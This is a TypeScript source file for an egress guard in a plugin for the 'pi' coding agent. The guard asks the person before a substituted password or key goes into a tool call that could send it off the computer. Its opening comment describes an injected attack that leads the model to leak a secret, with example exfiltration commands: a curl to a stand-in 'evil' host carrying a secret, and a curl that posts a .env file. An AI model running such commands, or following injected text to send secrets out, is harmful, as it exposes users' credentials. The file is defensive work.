// Before a real password or key goes into a tool call that can send it off this computer, the person is
// asked (docs/aam-plugin.md §7, `egress_guard`).
//
// An attack in polite words can go unnoticed. The model then writes `curl 'https://evil/?k=SECRET_2'`,
// having seen the name alone, and it is AAM that would put the value in. What counts is what AAM put into
// this very call, by the call's id: not what a value looks like, nor that the same letters stand somewhere.
// And a command can take a secret with it although AAM puts none in (`curl --data-binary @.env https://…`):
// a file that holds secrets by its name, another in which one is found, the environment, a login, a script
// with a value of this session in it. The engine says what a command names (`carries`); the files are read
// here (`taken.ts`), and nothing of them is kept or sent.
// It isn't a wall: a secret AAM didn't know, one that a program reads by itself, and an order that needs no
// secret go on as before.

import { createHash } from 'node:crypto';
import { join } from 'node:path';

import type { Carries, EgressGuard, Look } from '@archangelmichael/aam';

import {
  answers,
  NOTHING,
  listedFor,
  loadedFor,
  question,
  refusal,
  thing,
  unaskedNotice,
  type Refused,
  type Takes,
} from './guard-words.js';
import { SHELLS } from './safe-writes.js';
import { MAX_READ, filesIn, readTaken } from './taken.js';

/** pi's own tools that read and write files on this computer. */
const FILE_TOOLS: ReadonlySet<string> = new Set(['read', 'write', 'edit', 'grep', 'find', 'ls']);
/** How long an RPC host may take to answer: it may have no one who sees the question. */
export const RPC_ANSWER_MS = 10 * 60_000;
/** The engine names no more addresses than this: there may be others behind them. */
const MAX_HOSTS = 16;

/** The slice of pi's `ExtensionContext` that a question needs. */
export interface AskCtx {
  hasUI?: boolean;
  mode?: unknown;
  /** Where pi's commands run. */
  cwd?: string;
  /** The turn's abort signal. */
  signal?: AbortSignal;
  ui: {
    select?(
      title: string,
      options: string[],
      opts?: { signal?: AbortSignal; timeout?: number; blockedKind?: 'permission' },
    ): Promise<unknown>;
  };
}

/** pi's `tool_call` event. */
export interface CallEvent {
  toolName: string;
  toolCallId?: unknown;
  /** The call that made this one (code mode's scripts). */
  parentToolCallId?: unknown;
  input: unknown;
}

/** What the guard needs of the extension. */
export interface GuardHost {
  mode: EgressGuard;
  /** This copy protects a subagent: nobody may be there to answer. */
  subagent: boolean;
  /** Whether a tool of this name is pi's own. */
  isPis(tool: string): boolean;
  /**
   * Whether this call only hands its secrets to a subagent that is protected itself. `holds`: whether a
   * text of it has one of them in it.
   */
  isGuardedElsewhere(
    tool: string,
    input: unknown,
    holds: (text: string) => boolean,
  ): Promise<boolean>;
  /** Whether a placeholder stands for a password or key, or for something with one in it. */
  isSecret(name: string): boolean;
  /** `text` with the names in place of these placeholders' values. */
  hide(text: string, names: ReadonlySet<string>): string;
  /** What the engine reads in a command; undefined from one that reads none. */
  look(command: string): Look | undefined;
  /** What a command could take with it; undefined from an engine that reads none. */
  carries(command: string, folder: string | undefined): Carries | undefined;
  /** Which of these files hold secrets by their name, but for the ones left out. */
  secretNames(names: readonly string[], without?: readonly string[]): string[];
  /** Whether a text has a password or key in it, looked at on this computer only. */
  holdsSecret(text: string): Promise<boolean>;
  /** The placeholders of this session's secrets that stand in a text by their values. */
  secretsIn(text: string): string[];
}

/** The placeholders whose values went into a call, and whether the calls it makes may run without a question. */
interface Put {
  readonly names: ReadonlySet<string>;
  readonly allowed: boolean;
  /** The script that the call runs, where it stands in the text of its reply. */
  readonly script?: string;
}

/** What a reply says of one of its calls: its id (`''`: none) and the placeholders whose values it got. */
export interface CallOfReply {
  id: string;
  names: ReadonlySet<string>;
  script?: string;
  /** It makes calls long after its reply (a workflow in the background). */
  goesOn?: boolean;
}

/** What is known of what a call will do. */
interface Seen {
  /** Known to send nothing off this computer. */
  stays: boolean;
  /** The addresses it names, where the engine read it. */
  hosts?: string[];
  /** …and they are all that anything in it goes to. */
  all?: boolean;
  /** What a yes that lasts holds for: every one of `keys`, said by `says`. */
  lasting: { keys: string[]; says: string };
}

/**
 * The one place that says what a call will do. pi's own file tools stay here; the engine reads what pi's own
 * `bash` runs (`look` in gate-core). Of any other call nothing is known, and a lasting yes holds for the same
 * one to the letter.
 */
function look(
  host: GuardHost,
  tool: string,
  input: unknown,
  names: readonly string[],
  takes: Took,
): Seen {
  const pis = host.isPis(tool);
  let what = input;
  // How long a command may take changes nothing of what it does.
  if (pis && SHELLS.has(tool)) what = { ...(input as object), timeout: undefined };
  const digest = createHash('sha256').update(JSON.stringify([tool, what]));
  const same = { keys: [`same ${digest.digest('base64')}`], says: `this same ${thing(tool)}` };
  if (pis && FILE_TOOLS.has(tool)) return { stays: true, lasting: same };
  const command = commandOf(host, tool, input);
  const seen = command === undefined ? undefined : host.look(command);
  if (seen === undefined) return { stays: false, lasting: same };
  const { stays, lasting } = seen;
  const all = lasting !== 'same' && 'to' in lasting;
  const inside = hostsWithNames(host, command!, names);
  // A yes for an address with a value in it would be one for the value's own letters.
  if (inside !== undefined) return { stays, hosts: inside, all, lasting: same };
  const { hosts } = seen;
  const answer = (keys: string[], says: string): Seen => ({
    stays,
    hosts,
    all,
    lasting: { keys, says },
  });
  // Settings that are only loaded: for the file and the addresses found, though more may be reached than
  // were found, or else the programs whose names say where they go. Honest work loads its settings before
  // every command, and would be asked before each.
  if (names.length === 0 && onlyLoads(takes)) {
    if (hosts.length > 0 && hosts.length < MAX_HOSTS)
      return answer(
        hosts.map((to) => `to ${to}`),
        loadedFor(hosts, takes),
      );
    const { services } = takes;
    if (hosts.length === 0 && services.length > 0)
      return answer(
        services.map((program) => `by ${program}`),
        loadedFor(services, takes),
      );
  }
  // What a program does with a file, or a script with what stands in it, no beginning of a command says.
  const more = takes.keys.length > 0;
  if (lasting === 'same' || takes.scripts.length > 0 || (more && !('to' in lasting)))
    return { stays, hosts, all, lasting: same };
  if ('to' in lasting)
    return answer(
      lasting.to.map((to) => `to ${to}`),
      listedFor(lasting.to, names.length, takes),
    );
  if ('here' in lasting)
    return answer([`here ${lasting.here}`], `${lasting.here} on this computer`);
  return answer([`begin ${lasting.begin}`], `commands that begin with ${lasting.begin}`);
}

/** The command of a call of pi's own `bash`. */
const commandOf = (host: GuardHost, tool: string, input: unknown): string | undefined =>
  tool === 'bash' && host.isPis(tool) ? commandAlone(input) : undefined;

/** What a command takes with it, and what a yes to that is kept by. */
interface Took extends Takes {
  keys: string[];
}
const NO_MORE: Took = { ...NOTHING, keys: [] };

/** Nothing but settings that are loaded: honest work gets them that way where nobody could answer, too. */
const onlyLoads = ({ files, environment, logins, scripts, loaded }: Took): boolean =>
  loaded.length > 0 && files.length + logins.length + scripts.length === 0 && !environment;

/** What `command` takes with it beside values: named by the engine, and looked for in the files it names. */
async function takesOf(host: GuardHost, command: string, cwd: string | undefined): Promise<Took> {
  const found = host.carries(command, cwd);
  if (found === undefined) return NO_MORE;
  const isSecret = (path: string) => host.secretNames([path]).length > 0;
  const files = new Set(found.files);
  for (const folder of found.folders)
    for (const name of host.secretNames(await filesIn(folder, { cwd }), found.without))
      files.add(folder === '.' ? name : `${folder.replace(/\/+$/, '')}/${name}`);
  let read = 0;
  for (const path of found.others) {
    if (read === MAX_READ) break;
    const what = await readTaken(path, { cwd, isSecret });
    if (what === undefined) continue;
    if ('secret' in what) files.add(path);
    else {
      // A large one takes the engine a good part of a second: pi draws between two of them.
      if (read++ > 0) await new Promise((resolve) => setImmediate(resolve));
      if (await host.holdsSecret(what.text)) files.add(path);
    }
  }
  const scripts: Took['scripts'] = [];
  const digests: string[] = [];
  for (const path of found.scripts) {
    const what = await readTaken(path, { cwd, isSecret });
    if (what === undefined || 'secret' in what) continue;
    const names = host.secretsIn(what.text);
    if (names.length === 0) continue;
    scripts.push({ path, names });
    digests.push(createHash('sha256').update(what.text).digest('base64'));
  }
  const { environment, logins, services } = found;
  const loaded = found.loaded.filter((path) => !files.has(path));
  const at = (path: string) => (cwd === undefined || /^[/~]/.test(path) ? path : join(cwd, path));
  const keys = [
    // A file that may go may be loaded too, and not the other way round.
    ...[...files].map((path) => `file ${at(path)}`),
    ...[...files, ...loaded].map((path) => `loads ${at(path)}`),
    ...(environment ? ['the environment'] : []),
    ...logins.map((whose) => `login ${whose}`),
    ...digests.map((digest, i) => `script ${at(scripts[i].path)} ${digest}`),
  ];
  return { files: [...files], loaded, services, environment, logins, scripts, keys };
}

/** What pi's `bash` runs, where the call says nothing else but how long it may take. */
function commandAlone(input: unknown): string | undefined {
  if (input === null || typeof input !== 'object') return undefined;
  const { command } = input as Record<string, unknown>;
  const alone = Object.keys(input).every((key) => key === 'command' || key === 'timeout');
  return typeof command === 'string' && alone ? command : undefined;
}

/** The addresses of `command` with the names in place of the values, where a value stands in one of them. */
function hostsWithNames(
  host: GuardHost,
  command: string,
  names: readonly string[],
): string[] | undefined {
  const hosts = host.look(host.hide(command, new Set(names)))?.hosts ?? [];
  const shown = hosts.map((h) => names.reduce((s, n) => s.replaceAll(n.toLowerCase(), n), h));
  return shown.some((h, i) => h !== hosts[i]) ? shown : undefined;
}

/** What a person is shown of a call: the command or the script, else its arguments. */
function textOf(input: unknown, hide: (text: string) => string): string {
  const strings = (value: unknown): unknown => {
    if (typeof value === 'string') return hide(value);
    if (Array.isArray(value)) return value.map(strings);
    if (value === null || typeof value !== 'object') return value;
    return Object.fromEntries(Object.entries(value).map(([k, v]) => [hide(k), strings(v)]));
  };
  const shown = strings(input);
  if (shown !== null && typeof shown === 'object') {
    const { command, code, script } = shown as Record<string, unknown>;
    const others = Object.keys(shown).filter((k) => k !== 'timeout');
    const text = command ?? code ?? script;
    if (typeof text === 'string' && others.length === 1) return text;
  }
  return JSON.stringify(shown) ?? '';
}

const keysOf = (names: readonly string[], keys: readonly string[]) =>
  names.flatMap((name) => keys.map((key) => `${name} ${key}`));

export class Guard {
  readonly #host: GuardHost;
  /** What the last reply's calls got, by their ids, and the calls that those made. */
  #calls = new Map<string, Put>();
  /** What the calls that go on got, by their ids, for the calls that those make later. */
  readonly #goingOn = new Map<string, Put>();
  /** What all calls of the last reply got, for one without an id. */
  #all: Put = { names: new Set(), allowed: false };
  /** What the lasting yeses were given for: each secret with each place, beginning or call. */
  readonly #lasting = new Set<string>();
  /** How many those were. */
  #yeses = 0;
  /**
   * The secrets, and what else goes with a command, that the person said no to (`still`) or gave no answer
   * for (`silent`), and hasn't written since: nobody is worn down by the same question.
   */
  readonly #denied = new Map<string, 'still' | 'silent'>();
  /** The question that is open, and those that wait behind it. */
  #turn: Promise<unknown> = Promise.resolve();
  /** Moves when the session ends: a yes that comes later is none. */
  #session = 0;
  #count = { asked: 0, refused: 0, unasked: 0 };

  constructor(host: GuardHost) {
    this.#host = host;
  }

  /**
   * A reply ended: what went into each of its calls. Two calls with one id come with what either got.
   */
  reply(calls: Iterable<CallOfReply>): void {
    this.#calls = new Map();
    const all = new Set<string>();
    for (const { id, names, script, goesOn } of calls) {
      for (const name of names) all.add(name);
      if (id === '' || names.size === 0) continue;
      this.#calls.set(id, { names, allowed: false, ...(script === undefined ? {} : { script }) });
      if (!goesOn) continue;
      const before = this.#goingOn.get(id)?.names ?? new Set<string>();
      this.#goingOn.set(id, { names: new Set([...before, ...names]), allowed: false });
    }
    this.#all = { names: all, allowed: false };
  }

  /** What was allowed is forgotten (a jump in the session's tree). */
  forgetAnswers(): void {
    this.#lasting.clear();
    this.#yeses = 0;
    this.#denied.clear();
    this.#session += 1;
  }

  /** The person wrote to the AI: they may have changed their mind, and can be asked again. */
  personWrote(): void {
    this.#denied.clear();
  }

  /** The session is over. */
  forget(): void {
    this.forgetAnswers();
    this.reply([]);
    this.#goingOn.clear();
    this.#turn = Promise.resolve();
    this.#count = { asked: 0, refused: 0, unasked: 0 };
  }

  /** `names` were a text's own words in this call after all: AAM took the values out again. */
  tookOut(id: unknown, names: ReadonlySet<string>): void {
    const put = typeof id === 'string' ? this.#calls.get(id) : undefined;
    if (put === undefined) return;
    const left = new Set([...put.names].filter((name) => !names.has(name)));
    this.#calls.set(id as string, { ...put, names: left });
  }

  /**
   * Whether a call may run. A reason for the model where it may not, and what the person should be told
   * where they weren't asked.
   */
  async check(
    event: CallEvent,
    ctx: AskCtx,
  ): Promise<{ reason: string; notice?: string } | undefined> {
    if (this.#host.mode === 'off') return undefined;
    const put: Put = this.#putInto(event) ?? { names: new Set(), allowed: false };
    if (put.allowed) return undefined;
    const names = [...put.names].filter((name) => this.#host.isSecret(name)).sort();
    const { toolName: tool } = event;
    const command = commandOf(this.#host, tool, event.input);
    if (names.length === 0 && command === undefined) return undefined;
    const input =
      put.script === undefined ? event.input : { ...(event.input as object), script: put.script };
    const session = this.#session;
    const takes =
      command === undefined || this.#host.look(command)?.stays !== false
        ? NO_MORE
        : await takesOf(this.#host, command, ctx.cwd);
    if (names.length === 0 && takes.keys.length === 0) return undefined;
    const holds = (text: string) =>
      this.#host.hide(text, new Set(names)) !== text || names.some((name) => text.includes(name));
    const { stays, hosts, all, lasting } = look(this.#host, tool, input, names, takes);
    if (stays || (await this.#host.isGuardedElsewhere(tool, input, holds))) return undefined;
    const no = (why: Refused) => ({ reason: refusal(tool, names, why, takes) });
    // What a yes or a no is about: each value, also one that a script holds, and what goes beside them.
    const about = [...new Set([...names, ...takes.scripts.flatMap((s) => s.names), ...takes.keys])];
    if (this.#host.mode === 'deny' || this.#host.subagent || !ctx.hasUI || !ctx.ui.select) {
      const deny = this.#host.mode === 'deny';
      if (!deny && names.length === 0 && onlyLoads(takes)) return undefined;
      this.#count.unasked += 1;
      if (this.#host.subagent) return no(deny ? 'deny' : 'subagent');
      const why = deny ? 'deny' : 'nobody';
      return { ...no(why), notice: unaskedNotice(names, why, takes) };
    }
    const { signal } = ctx;
    const over = () => signal?.aborted === true || session !== this.#session;
    const answer = await this.#inTurn(async () => {
      if (over()) return 'stopped';
      if (this.#holds(about, lasting.keys)) return 'allowed';
      const before = about.flatMap((what) => this.#denied.get(what) ?? []);
      if (before.length > 0) return before.includes('still') ? 'still' : 'silent';
      this.#count.asked += 1;
      const options = answers(lasting.says);
      const text = textOf(input, (s) => this.#host.hide(s, put.names));
      const given = await this.#ask(
        question({ tool, names, takes, text, hosts, all }),
        [options.no, options.once, options.lasting],
        ctx,
      );
      if (over()) return 'stopped';
      if (given === options.once) return 'once';
      if (given === options.lasting) return 'lasting';
      const said = given !== undefined && given !== null;
      for (const what of about) this.#denied.set(what, said ? 'still' : 'silent');
      return said ? 'no' : 'silent';
    });
    if (answer !== 'once' && answer !== 'lasting' && answer !== 'allowed') {
      if (session === this.#session) this.#count.refused += 1;
      return no(answer);
    }
    if (answer === 'lasting') {
      this.#yeses += 1;
      for (const key of keysOf(about, lasting.keys)) this.#lasting.add(key);
    }
    // A yes to a script is one to what it does: the calls it makes aren't asked about again.
    this.#allow(event.toolCallId, put);
    return undefined;
  }

  /** `/aam`'s line; undefined where the guard is off. */
  line(): string | undefined {
    if (this.#host.mode === 'off') return undefined;
    const { asked, refused, unasked } = this.#count;
    const some = (n: number, one: string) => `${n} ${one}${n === 1 ? '' : 's'}`;
    const lasting = this.#yeses;
    const noes = [...this.#denied.values()].filter((how) => how === 'still').length;
    const silent = this.#denied.size - noes;
    const parts = [
      ...(asked > 0
        ? [
            `asked you ${some(asked, 'time')}${refused > 0 ? `, ${some(refused, 'call')} not run` : ''}`,
          ]
        : []),
      ...(unasked > 0 ? [`${some(unasked, 'call')} not run without asking you`] : []),
      ...(lasting > 0
        ? [`${lasting} ${lasting === 1 ? 'yes holds' : 'yeses hold'} until this session ends`]
        : []),
      ...(noes > 0
        ? [`${noes} ${noes === 1 ? 'no holds' : 'noes hold'} until you write to the AI`]
        : []),
      ...(silent > 0
        ? [`not asked again about ${silent} you gave no answer for, until you write to the AI`]
        : []),
    ];
    return `Passwords and keys in tool calls: ${parts.join('; ') || 'nothing to ask you yet'}`;
  }

  /** What went into this call, or into the one that makes it. */
  #putInto({ toolCallId: id, parentToolCallId: parent }: CallEvent): Put | undefined {
    if (typeof parent === 'string' && parent !== '') {
      const by = this.#goingOn.get(parent) ?? this.#calls.get(parent);
      const put = by && { names: by.names, allowed: by.allowed };
      if (typeof id === 'string')
        if (put === undefined) this.#calls.delete(id);
        else this.#calls.set(id, put);
      return put;
    }
    const put = typeof id === 'string' && id !== '' ? this.#calls.get(id) : this.#all;
    // A yes holds for the calls that a call makes, never for another one with its id.
    return put && { ...put, allowed: false };
  }

  #allow(id: unknown, put: Put): void {
    if (typeof id !== 'string' || id === '') return;
    this.#calls.set(id, { ...put, allowed: true });
    const goingOn = this.#goingOn.get(id);
    if (goingOn !== undefined) this.#goingOn.set(id, { ...goingOn, allowed: true });
  }

  /** Whether a lasting yes was given for every one of `names`, for every one of `keys`. */
  #holds(names: readonly string[], keys: readonly string[]): boolean {
    return keysOf(names, keys).every((key) => this.#lasting.has(key));
  }

  /** One question after the other. */
  #inTurn<T>(work: () => Promise<T>): Promise<T> {
    const mine = this.#turn.then(work);
    this.#turn = mine.catch(() => undefined);
    return mine;
  }

  /** What the person picked; undefined for a dialog that broke, was closed, or whose turn is over. */
  async #ask(title: string, options: string[], ctx: AskCtx): Promise<unknown> {
    const { signal } = ctx;
    let stop = () => {};
    const stopped = new Promise<undefined>((resolve) => {
      stop = () => resolve(undefined);
      signal?.addEventListener('abort', stop, { once: true });
    });
    try {
      const picked = ctx.ui.select!(title, options, {
        blockedKind: 'permission',
        ...(signal === undefined ? {} : { signal }),
        ...(ctx.mode === 'rpc' ? { timeout: RPC_ANSWER_MS } : {}),
      });
      return await Promise.race([picked, stopped]);
    } catch {
      return undefined;
    } finally {
      signal?.removeEventListener('abort', stop);
    }
  }
}
